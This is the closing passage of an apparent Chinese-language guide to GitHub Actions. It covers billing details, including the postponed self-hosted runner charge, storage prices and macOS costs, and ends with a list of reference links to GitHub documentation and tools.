  由 2026 年 3 月 1 日起對 self-hosted runner 用量收取每分鐘 USD 0.002 的「Actions cloud platform charge」，其後宣布押後，以重新評估做法
  （[changelog](https://github.blog/changelog/2025-12-16-coming-soon-simpler-pricing-and-a-better-experience-for-github-actions/)）。
  該 changelog 指 public repository 的用量將維持免費。截至 2026 年 12 月，我未有找到新的生效日期（該 changelog 以外的資料未經核實），
  規劃前請先查閱計費文件。
- 額外 artifact 儲存每 GB 每月 USD 0.25，額外快取儲存每 GB 每月 USD 0.07。
- 沒有付款方式的話，包含額度用完便會封鎖使用。有付款方式的話，額外用量會從中扣款，所以請為 Actions 設定 budget。

在 private repository，macOS 是最貴的：大約是 Linux 費率的十倍。我只在 `main` 或加了特定 label 時才跑 macOS job，不會每次 PR push 都跑。

## 參考資料

- [Workflow syntax for GitHub Actions](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax)
- [Events that trigger workflows](https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows)
- [Securely using pull_request_target](https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target)
- [Secure use reference](https://docs.github.com/en/actions/reference/security/secure-use)
- [Script injections](https://docs.github.com/en/actions/concepts/security/script-injections)
- [Deployments and environments](https://docs.github.com/en/actions/reference/workflows-and-actions/deployments-and-environments)
- [OpenID Connect reference](https://docs.github.com/en/actions/reference/security/oidc)
- [Configuring OpenID Connect in Amazon Web Services](https://docs.github.com/en/actions/how-tos/secure-your-work/security-harden-deployments/oidc-in-aws)
- [Reusing workflow configurations](https://docs.github.com/en/actions/reference/workflows-and-actions/reusing-workflow-configurations)
- [Dependency caching reference](https://docs.github.com/en/actions/reference/workflows-and-actions/dependency-caching)
- [GitHub-hosted runners reference](https://docs.github.com/en/actions/reference/runners/github-hosted-runners)
- [Actions limits](https://docs.github.com/en/actions/reference/limits)
- [Enabling debug logging](https://docs.github.com/en/actions/how-tos/monitor-workflows/enable-debug-logging)
- [GitHub Actions billing](https://docs.github.com/en/billing/concepts/product-billing/github-actions)
- [GITHUB_TOKEN concepts](https://docs.github.com/en/actions/concepts/security/github_token)
- [Secrets reference](https://docs.github.com/en/actions/reference/security/secrets)
- [Changelog: simpler pricing for GitHub Actions](https://github.blog/changelog/2025-12-16-coming-soon-simpler-pricing-and-a-better-experience-for-github-actions/)
- [actions/runner-images](https://github.com/actions/runner-images)
- [actions/checkout](https://github.com/actions/checkout)
- [aws-actions/configure-aws-credentials](https://github.com/aws-actions/configure-aws-credentials)
- [OpenSSF Scorecard](https://github.com/ossf/scorecard)
- [nektos/act](https://github.com/nektos/act)
